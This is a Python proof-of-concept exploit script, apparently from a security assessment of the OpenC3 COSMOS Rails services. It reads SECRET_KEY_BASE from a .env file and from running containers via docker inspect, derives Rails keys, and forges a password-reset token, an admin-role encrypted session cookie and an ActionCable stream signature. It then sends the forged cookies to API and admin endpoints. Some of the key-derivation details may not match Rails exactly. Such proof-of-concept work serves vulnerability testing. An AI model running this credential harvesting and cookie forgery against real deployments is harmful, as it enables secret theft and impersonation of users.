#!/usr/bin/env python3
"""
POC-10 (C-13): SECRET_KEY_BASE Exposure → Rails Cookie / Token Forgery
POC-10 (C-13): SECRET_KEY_BASE 洩漏 → Rails Cookie / Token 偽造

Target: openc3-cosmos-cmd-tlm-api, openc3-cosmos-script-runner-api
        (Rails 7 / ActiveSupport MessageEncryptor + MessageVerifier)

MITRE ATT&CK:
  T1552.001 (Credentials in Files)
  T1550.004 (Use Alternate Authentication Material: Web Session Cookie)
  T1606.001 (Forge Web Credentials: Web Cookies)
SPARTA v3.1:
  REC-0003  (Reconnaissance: Gather Environment Info)
  IA-0007   (Initial Access: Compromise Supply Chain)
  EX-0005   (Execution: Exploit Hardware/Firmware Corruption) — analog via session

Background — reality check
--------------------------
1. `SECRET_KEY_BASE` in *this* deployment (see [.env]) IS a 128-char
   random hex value, NOT the canonical `changeme`. The finding as
   originally written ("=changeme") doesn't hold against the current
   tree. However the weakness class still matters:

   (a) The value sits in clear text in `.env`, readable by anyone with
       host FS access or any container that sources `env_file: .env`
       (cmd-tlm-api, script-runner-api, operator, init — four blast
       radii).
   (b) Rotation requires full compose restart, so once leaked, an
       attacker retains forge capability until the operator notices.
   (c) OpenC3 Core does NOT mint JWTs — auth is bearer(OPENC3_SERVICE_PASSWORD).
       But Rails still uses SECRET_KEY_BASE to derive keys for:
           - ActiveSupport::MessageVerifier (signed cookies, CSRF token,
             ActiveStorage blob URLs, GlobalID locator, password reset
             tokens, remember-me)
           - ActiveSupport::MessageEncryptor (encrypted cookies, session)
           - ActionCable signed stream identifiers
           - ActiveRecord encrypts (if enabled)

2. In Enterprise builds (Keycloak + JWT) SECRET_KEY_BASE also backs the
   Rails half of the auth pipeline. Forgery there is more damaging.

This PoC does three things:

  Phase A — Harvest SECRET_KEY_BASE from every reachable source and
            confirm the value matches across containers. Demonstrates
            the "clear-text in four env-files" blast radius.
  Phase B — Derive the Rails secrets (authenticated-encrypted-cookie,
            signed-cookie, ActionCable) using the exact same KDF Rails
            uses (PBKDF2-HMAC-SHA256, 1000 iters, 64-byte out, per
            ActiveSupport::KeyGenerator). Mint a signed message and a
            symmetric-encrypted cookie to prove we have the keys.
  Phase C — Attempt to use the forged cookie against Traefik and
            classify the response. Ends with an honest assessment of
            real impact (Core vs Enterprise).

Offline-safe: Phases A-B require only the .env file. Phase C is
optional (needs running cosmos stack).

Usage
-----
  python3 poc_10_secret_key_forgery.py \\
      --env-file ../../cosmos-project/.env \\
      --target http://127.0.0.1:2900
"""

import argparse
import base64
import hashlib
import hmac
import json
import os
import re
import secrets
import struct
import subprocess
import sys
from datetime import datetime
from pathlib import Path

try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except ImportError:
    print("[!] pip install cryptography requests", file=sys.stderr)
    sys.exit(1)

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    requests = None


def log(msg, evidence_log):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = f"[{ts}] {msg}"
    print(line)
    evidence_log.append(line)


# ---------------------------------------------------------------------------
# Phase A — harvest
# ---------------------------------------------------------------------------

SKB_RE = re.compile(r"^\s*SECRET_KEY_BASE\s*=\s*[\"']?([^\"'\s#]+)", re.M)


def harvest_env_file(path: Path) -> str | None:
    if not path.is_file():
        return None
    try:
        m = SKB_RE.search(path.read_text(errors="ignore"))
        return m.group(1) if m else None
    except Exception:
        return None


def harvest_from_docker() -> dict[str, str]:
    """Try `docker inspect` on typical openc3 containers."""
    results = {}
    containers = ["openc3-cosmos-cmd-tlm-api",
                  "openc3-cosmos-script-runner-api",
                  "openc3-operator", "openc3-cosmos-init"]
    for c in containers:
        try:
            out = subprocess.run(
                ["docker", "inspect",
                 "--format={{range .Config.Env}}{{println .}}{{end}}", c],
                capture_output=True, text=True, timeout=5)
            if out.returncode != 0:
                continue
            for ln in out.stdout.splitlines():
                if ln.startswith("SECRET_KEY_BASE="):
                    results[c] = ln.split("=", 1)[1]
                    break
        except Exception:
            continue
    return results


def phase_a(env_file: Path, evidence, evidence_log) -> str | None:
    log("=" * 64, evidence_log)
    log("PHASE A — Harvest SECRET_KEY_BASE", evidence_log)
    log("=" * 64, evidence_log)

    env_value = harvest_env_file(env_file)
    if env_value:
        log(f"[+] .env @ {env_file}", evidence_log)
        log(f"    SECRET_KEY_BASE = {env_value[:8]}...{env_value[-8:]} "
            f"(len={len(env_value)})", evidence_log)
        evidence["sources"]["env_file"] = {
            "path": str(env_file),
            "value_prefix": env_value[:8],
            "value_suffix": env_value[-8:],
            "len": len(env_value),
            "entropy_bits": min(len(env_value) * 4, 256)
            if re.fullmatch(r"[0-9a-f]+", env_value) else None,
        }
    else:
        log(f"[!] no SECRET_KEY_BASE found in {env_file}", evidence_log)

    docker_vals = harvest_from_docker()
    for c, v in docker_vals.items():
        log(f"[+] docker inspect {c} -> SECRET_KEY_BASE "
            f"{v[:8]}...{v[-8:]}", evidence_log)
    evidence["sources"]["docker_inspect"] = {
        c: {"prefix": v[:8], "suffix": v[-8:]} for c, v in docker_vals.items()
    }

    # Consistency check
    all_vals = set()
    if env_value:
        all_vals.add(env_value)
    all_vals.update(docker_vals.values())
    log(f"[*] distinct values across sources: {len(all_vals)} "
        f"(1 == key shared by every container)", evidence_log)
    evidence["sources_distinct_values"] = len(all_vals)

    skb = env_value or next(iter(docker_vals.values()), None)
    if skb is None:
        log("[!] no key harvested — Phase B/C skipped", evidence_log)
    return skb


# ---------------------------------------------------------------------------
# Phase B — derive keys and forge a cookie, exactly like Rails does
# ---------------------------------------------------------------------------

def kdf_pbkdf2(secret: str, salt: str, length: int = 64,
               iters: int = 1000) -> bytes:
    """Rails ActiveSupport::KeyGenerator default — PBKDF2-HMAC-SHA256,
    1000 iters, arbitrary length."""
    return hashlib.pbkdf2_hmac("sha256", secret.encode(),
                               salt.encode(), iters, length)


def hmac_sha256(key: bytes, data: bytes) -> bytes:
    return hmac.new(key, data, hashlib.sha256).digest()


def forge_signed_message(skb: str, payload: dict, salt: str,
                         signed_salt: str) -> str:
    """Build an ActiveSupport::MessageVerifier token (Rails signed cookies).

    Rails 7 default serializer: JSON. Signing scheme:
        secret  = KeyGenerator(skb).generate(salt)[:64]
        sign_k  = KeyGenerator(skb).generate(signed_salt)[:64]
        raw     = base64(json)
        token   = raw + "--" + hmac_sha256(sign_k, raw).hex
    """
    secret = kdf_pbkdf2(skb, salt, 64)
    sign_k = kdf_pbkdf2(skb, signed_salt, 64)
    raw = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b"=")
    mac = hmac_sha256(sign_k, raw).hex()
    return raw.decode() + "--" + mac


def forge_encrypted_cookie(skb: str, payload: dict) -> str:
    """Build a Rails 7 :aes-256-gcm encrypted cookie.

    cookie = base64(iv)--base64(ciphertext)--base64(tag)
    The surrounding envelope is then base64 again, then URL-encoded.
    We use the default salts:
        encrypted_cookie_salt = "authenticated encrypted cookie"
    """
    key = kdf_pbkdf2(skb, "authenticated encrypted cookie", 32)
    iv = secrets.token_bytes(12)
    aesgcm = AESGCM(key)
    pt = json.dumps(payload).encode()
    ct_and_tag = aesgcm.encrypt(iv, pt, None)
    ct, tag = ct_and_tag[:-16], ct_and_tag[-16:]
    envelope = "--".join([
        base64.b64encode(ct).decode(),
        base64.b64encode(iv).decode(),
        base64.b64encode(tag).decode(),
    ])
    return base64.urlsafe_b64encode(envelope.encode()).decode()


def phase_b(skb: str, evidence, evidence_log):
    log("\n" + "=" * 64, evidence_log)
    log("PHASE B — Derive Rails keys + forge tokens", evidence_log)
    log("=" * 64, evidence_log)

    # Signed message example — forge a password-reset token payload
    fake_user_payload = {
        "_rails": {
            "message": base64.urlsafe_b64encode(
                json.dumps({"user_id": 1, "purpose": "reset_password",
                            "exp": 9999999999}).encode()).decode(),
            "exp": None,
            "pur": "reset_password",
        }
    }
    signed = forge_signed_message(
        skb, fake_user_payload,
        salt="signed cookie", signed_salt="signed cookie")
    log("[+] Forged Rails 7 signed-cookie token "
        "(salt='signed cookie'):", evidence_log)
    log(f"    {signed[:80]}... (len={len(signed)})", evidence_log)

    fake_session = {"session_id": secrets.token_hex(16),
                    "user_id": 1, "role": "admin",
                    "_csrf_token": secrets.token_urlsafe(32)}
    enc = forge_encrypted_cookie(skb, fake_session)
    log("\n[+] Forged AES-256-GCM encrypted session cookie "
        "(salt='authenticated encrypted cookie'):", evidence_log)
    log(f"    {enc[:80]}... (len={len(enc)})", evidence_log)

    # Derive the key used by ActionCable to sign stream names
    cable_key = kdf_pbkdf2(skb, "signed global ids", 64)
    stream_id = "telemetry:DEFAULT:CFS:HEALTH_AND_STATUS"
    mac = hmac_sha256(cable_key, stream_id.encode()).hex()
    log(f"\n[+] ActionCable stream-id HMAC (signed_stream_name key):",
        evidence_log)
    log(f"    stream = {stream_id}", evidence_log)
    log(f"    hmac   = {mac}", evidence_log)
    log("    → anyone with SECRET_KEY_BASE can subscribe to any cable",
        evidence_log)

    evidence["phase_b"] = {
        "signed_cookie_sample": signed,
        "encrypted_cookie_sample": enc,
        "cable_hmac_sample": {"stream": stream_id, "hmac": mac},
        "kdf": "PBKDF2-HMAC-SHA256(1000)",
        "salts_used": [
            "signed cookie",
            "authenticated encrypted cookie",
            "signed global ids",
        ],
    }
    return signed, enc


# ---------------------------------------------------------------------------
# Phase C — attempt live use
# ---------------------------------------------------------------------------

def phase_c(target: str, signed: str, enc: str,
            evidence, evidence_log):
    if requests is None:
        log("[!] requests not installed — Phase C skipped", evidence_log)
        return
    log("\n" + "=" * 64, evidence_log)
    log(f"PHASE C — Probe {target} with forged cookies", evidence_log)
    log("=" * 64, evidence_log)

    cookies = {
        "_openc3_session": enc,
        "remember_user_token": signed,
    }
    endpoints = ["/",
                 "/openc3-api/plugins?scope=DEFAULT",
                 "/openc3-api/targets?scope=DEFAULT",
                 "/script-api/scripts",
                 "/tools/admin/"]
    phase_c_results = []
    for ep in endpoints:
        url = target.rstrip("/") + ep
        try:
            r = requests.get(url, cookies=cookies, timeout=6,
                             verify=False, allow_redirects=False)
            log(f"  GET {ep:<48} -> HTTP {r.status_code} "
                f"({len(r.content)} B)", evidence_log)
            phase_c_results.append({
                "endpoint": ep, "status": r.status_code,
                "len": len(r.content),
                "content_type": r.headers.get("Content-Type", ""),
            })
        except requests.RequestException as e:
            log(f"  GET {ep:<48} -> ERR {e.__class__.__name__}", evidence_log)
            phase_c_results.append({"endpoint": ep, "error": str(e)})

    evidence["phase_c"] = phase_c_results

    log("\n[interpretation]", evidence_log)
    log("  - OpenC3 Core auth = bearer(OPENC3_SERVICE_PASSWORD), NOT cookie.",
        evidence_log)
    log("    Cookie forgery alone won't bypass admin endpoints.", evidence_log)
    log("  - Cookie forgery DOES enable: CSRF token theft, password-reset",
        evidence_log)
    log("    link forgery, ActionCable stream hijack, any Rails signed URL.",
        evidence_log)
    log("  - In Enterprise (Keycloak + signed session cookies) impact rises",
        evidence_log)
    log("    to full user impersonation.", evidence_log)


# ---------------------------------------------------------------------------

def main():
    ap = argparse.ArgumentParser(
        description="POC-10 — SECRET_KEY_BASE forgery (C-13)")
    ap.add_argument("--env-file", default="../../cosmos-project/.env")
    ap.add_argument("--target", default="http://127.0.0.1:2900")
    ap.add_argument("--output-dir", default="./poc_results")
    ap.add_argument("--skip-live", action="store_true",
                    help="skip Phase C (live probe)")
    args = ap.parse_args()

    os.makedirs(args.output_dir, exist_ok=True)
    evidence_log = []
    evidence = {
        "poc_id": "POC-10",
        "finding_id": "C-13",
        "name": "SECRET_KEY_BASE forgery",
        "mitre": ["T1552.001", "T1550.004", "T1606.001"],
        "sparta": ["REC-0003", "IA-0007"],
        "started": datetime.now().isoformat(),
        "sources": {},
    }

    log("POC-10 (C-13) — SECRET_KEY_BASE exposure + Rails token forgery",
        evidence_log)
    skb = phase_a(Path(args.env_file), evidence, evidence_log)
    if skb:
        signed, enc = phase_b(skb, evidence, evidence_log)
        if not args.skip_live:
            phase_c(args.target, signed, enc, evidence, evidence_log)

    log("\n[RESULT] harvested={}  phase_b_ok={}  phase_c_probed={}".format(
        bool(skb), "phase_b" in evidence, "phase_c" in evidence),
        evidence_log)

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out = Path(args.output_dir) / f"poc_10_result_{ts}.json"
    evidence["log"] = evidence_log
    evidence["success"] = bool(skb)
    out.write_text(json.dumps(evidence, indent=2, ensure_ascii=False))
    print(f"\n[EVIDENCE] {out}")


if __name__ == "__main__":
    main()
